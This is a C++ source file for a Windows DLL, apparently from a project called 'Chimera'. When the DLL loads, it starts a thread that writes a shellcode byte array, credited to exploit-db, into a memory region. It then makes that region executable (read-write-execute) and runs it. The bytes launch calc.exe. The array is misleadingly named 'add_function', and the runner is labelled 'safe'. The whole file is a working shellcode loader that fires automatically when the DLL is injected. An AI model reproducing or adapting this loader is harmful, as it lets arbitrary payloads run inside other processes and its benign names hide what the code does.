#include <thread>

#include "chimera/core/allocator.hpp"
#include "chimera/utils/logger.hpp"

namespace chimera
{
    static int64_t execute_shellcode_safe(void* func_ptr, int64_t a, int64_t b)
    {
        using PayloadFunc = void (*)();
        auto func = reinterpret_cast<PayloadFunc>(func_ptr);

        CHIMERA_LOG_DEBUG("Executing shellcode at: {:#x} with args: {}, {}", reinterpret_cast<uintptr_t>(func_ptr), a, b);

        __try
        {
            func();
        }
        __except (EXCEPTION_EXECUTE_HANDLER)
        {
        }
        return -1;
    }

    void execute_demo(HMODULE module)
    {
        CHIMERA_LOG_INFO("Starting Chimera demo execution");

        auto& allocator = core::JITAllocator::instance();

        if (auto init_result = allocator.initialize(); !init_result)
        {
            CHIMERA_LOG_ERROR("Initialization failed: {}", init_result.error());
            FreeLibraryAndExitThread(module, 0);
            return;
        }

        // https://www.exploit-db.com/exploits/51634
        constexpr uint8_t add_function[] = {0x48, 0x31, 0xd2, 0x65, 0x48, 0x8b, 0x42, 0x60, 0x48, 0x8b, 0x70, 0x18, 0x48, 0x8b, 0x76, 0x20, 0x4c, 0x8b, 0x0e, 0x4d, 0x8b, 0x09,
                                            0x4d, 0x8b, 0x49, 0x20, 0xeb, 0x63, 0x41, 0x8b, 0x49, 0x3c, 0x4d, 0x31, 0xff, 0x41, 0xb7, 0x88, 0x4d, 0x01, 0xcf, 0x49, 0x01, 0xcf,
                                            0x45, 0x8b, 0x3f, 0x4d, 0x01, 0xcf, 0x41, 0x8b, 0x4f, 0x18, 0x45, 0x8b, 0x77, 0x20, 0x4d, 0x01, 0xce, 0xe3, 0x3f, 0xff, 0xc9, 0x48,
                                            0x31, 0xf6, 0x41, 0x8b, 0x34, 0x8e, 0x4c, 0x01, 0xce, 0x48, 0x31, 0xc0, 0x48, 0x31, 0xd2, 0xfc, 0xac, 0x84, 0xc0, 0x74, 0x07, 0xc1,
                                            0xca, 0x0d, 0x01, 0xc2, 0xeb, 0xf4, 0x44, 0x39, 0xc2, 0x75, 0xda, 0x45, 0x8b, 0x57, 0x24, 0x4d, 0x01, 0xca, 0x41, 0x0f, 0xb7, 0x0c,
                                            0x4a, 0x45, 0x8b, 0x5f, 0x1c, 0x4d, 0x01, 0xcb, 0x41, 0x8b, 0x04, 0x8b, 0x4c, 0x01, 0xc8, 0xc3, 0xc3, 0x41, 0xb8, 0x98, 0xfe, 0x8a,
                                            0x0e, 0xe8, 0x92, 0xff, 0xff, 0xff, 0x48, 0x31, 0xc9, 0x51, 0x48, 0xb9, 0x63, 0x61, 0x6c, 0x63, 0x2e, 0x65, 0x78, 0x65, 0x51, 0x48,
                                            0x8d, 0x0c, 0x24, 0x48, 0x31, 0xd2, 0x48, 0xff, 0xc2, 0x48, 0x83, 0xec, 0x28, 0xff, 0xd0};

        if (auto region_result = allocator.allocate_region(sizeof(add_function)); region_result.has_value())
        {
            void* jit_mem = *region_result;

            CHIMERA_LOG_INFO("Writing assembly code to JIT region...");

            if (allocator.write_to_region(jit_mem, add_function))
            {
                if (!allocator.protect_region(jit_mem, sizeof(add_function), PAGE_EXECUTE_READWRITE))
                {
                    CHIMERA_LOG_WARNING("Failed to protect JIT region as executable");
                }

                execute_shellcode_safe(jit_mem, 999, 1);
            }
            else
            {
                CHIMERA_LOG_ERROR("Failed to write assembly code to JIT region");
            }
        }
        else
        {
            CHIMERA_LOG_ERROR("Region allocation failed: {}", region_result.error());
        }

        CHIMERA_LOG_INFO("Demo execution finished, cleaning up...");
        FreeLibraryAndExitThread(module, 0);
    }

} // namespace chimera

BOOL APIENTRY DllMain(HMODULE module, DWORD reason, LPVOID)
{
    if (reason == DLL_PROCESS_ATTACH)
    {
        CHIMERA_LOG_INFO("Chimera DLL loaded into process");
        DisableThreadLibraryCalls(module);
        std::jthread demo_thread(chimera::execute_demo, module);
        demo_thread.detach();
    }
    return TRUE;
}
